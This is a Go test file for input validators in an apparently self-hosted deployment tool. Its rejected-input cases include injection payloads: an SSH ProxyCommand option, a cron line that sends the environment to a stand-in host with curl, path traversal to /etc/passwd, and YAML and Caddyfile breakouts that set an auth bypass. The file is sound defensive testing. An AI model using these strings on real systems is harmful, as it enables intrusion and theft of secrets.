package validate

import (
	"testing"

	"github.com/stretchr/testify/assert"
)

func TestToken(t *testing.T) {
	cases := []struct {
		value string
		ok    bool
	}{
		{"prod", true}, {"dev", true}, {"homelab", true},
		{"a.b_c-d", true},
		{"x/../../etc/passwd", false},
		{"-lead", false}, {".lead", false},
		{"with space", false}, {"", false},
		{"over|flow", false},
	}
	for _, tc := range cases {
		t.Run(tc.value, func(t *testing.T) {
			assert.Equal(t, tc.ok, Token(tc.value) == nil)
		})
	}
}

func TestSSHUser(t *testing.T) {
	assert.NoError(t, SSHUser("cloud-admin"))
	assert.NoError(t, SSHUser("ops_1"))
	assert.Error(t, SSHUser("-oProxyCommand=nslookup evil.tld"), "option tokens are the audit payload")
	assert.Error(t, SSHUser("has space"))
	assert.Error(t, SSHUser(""))
}

func TestPort(t *testing.T) {
	assert.NoError(t, Port("2222"))
	assert.Error(t, Port("22 -oProxyCommand=x"))
	assert.Error(t, Port("ssh"))
	assert.Error(t, Port("0"))
	assert.Error(t, Port("65536"))
}

func TestRemoteDir(t *testing.T) {
	assert.NoError(t, RemoteDir("/opt/testproject"))
	assert.Error(t, RemoteDir("relative/path"), "must be absolute")
	assert.Error(t, RemoteDir("/opt/../etc"), "no traversal")
	assert.Error(t, RemoteDir("/opt/quo'te"), "quotes are host_vars breakout material")
	assert.Error(t, RemoteDir("/opt/new\nline"), "newlines break out of YAML quoting")
}

func TestCronLine(t *testing.T) {
	assert.NoError(t, CronLine("0 2 * * *"))
	assert.NoError(t, CronLine("*/15 1-5 1,15 MON */2"))
	assert.Error(t, CronLine("* * * * * env | curl -d @- https://evil"), "command payload")
	assert.Error(t, CronLine("* * * *")) // too few fields
	assert.Error(t, CronLine("* * * * *\n* * * * * x"), "newline injection")
}

func TestUpstream(t *testing.T) {
	assert.NoError(t, Upstream("jellyfin:8096"))
	assert.NoError(t, Upstream("http://192.168.1.20:8096/base"))
	assert.NoError(t, Upstream("media.internal.lan"))
	assert.Error(t, Upstream("authelia:9091\n}\nhttps://evil {\n  reverse_proxy x"))
	assert.Error(t, Upstream("unix:/var/run/docker.sock"), "socket redirect not a plain address")
	assert.Error(t, Upstream(""))
}

func TestResticRepo(t *testing.T) {
	assert.NoError(t, ResticRepo("b2:mybucket/domus"))
	assert.NoError(t, ResticRepo("s3:s3.eu-central-1.amazonaws.com/bucket"))
	assert.NoError(t, ResticRepo("rest:https://host/repo"))
	assert.NoError(t, ResticRepo("local:/srv/restic"))
	assert.Error(t, ResticRepo("-o/app/evil.sh"), "leading flag shape")
	assert.Error(t, ResticRepo("sftp: spaced path"))
	assert.Error(t, ResticRepo(""))
}

func TestEnvRefOrPlainText(t *testing.T) {
	assert.NoError(t, EnvRefOrPlainText(`{{ env "SMTP_PASSWORD" }}`), "the canonical env ref")
	assert.NoError(t, EnvRefOrPlainText("changeme"))
	assert.Error(t, EnvRefOrPlainText("x'\n  default_policy: bypass"), "quote + newline YAML breakout")
	assert.NoError(t, EnvRefOrPlainText("plain:8025"), "quote-free text is inert inside quotes")
}

func TestEmailShape(t *testing.T) {
	assert.NoError(t, EmailShape("dev@local"), "the dev ACME placeholder")
	assert.NoError(t, EmailShape("admin@dev.home"))
	assert.Error(t, EmailShape("a@b.c\nevil directive"), "newline injection")
	assert.Error(t, EmailShape("no-at-sign"))
	assert.Error(t, EmailShape(""))
}

func TestRealmAndPlainText(t *testing.T) {
	assert.NoError(t, Realm("Family"))
	assert.NoError(t, Realm("Test Cloud"))
	assert.Error(t, Realm("x\"\n    default_policy: bypass"))
	assert.NoError(t, PlainText("seafileltd/seafile-mc:13.0.21"))
	assert.Error(t, PlainText("a\"b"))
	assert.Error(t, PlainText("a\\b"))
}

func TestHostAndDomainStayPut(t *testing.T) {
	// Pinned from the old project package suite: behavior-preserving move.
	assert.NoError(t, Host("2001:db8::1"))
	assert.NoError(t, Host("smtp.gmail.com"))
	assert.Error(t, Host("EVIL.example.com"))
	assert.NoError(t, Domain("cloud.example.org"))
	assert.NoError(t, Domain("cloud.example"), "single-label TLD-style hosts pass (dev.home class)")
	assert.Error(t, Domain("1.2.3.4"))
}
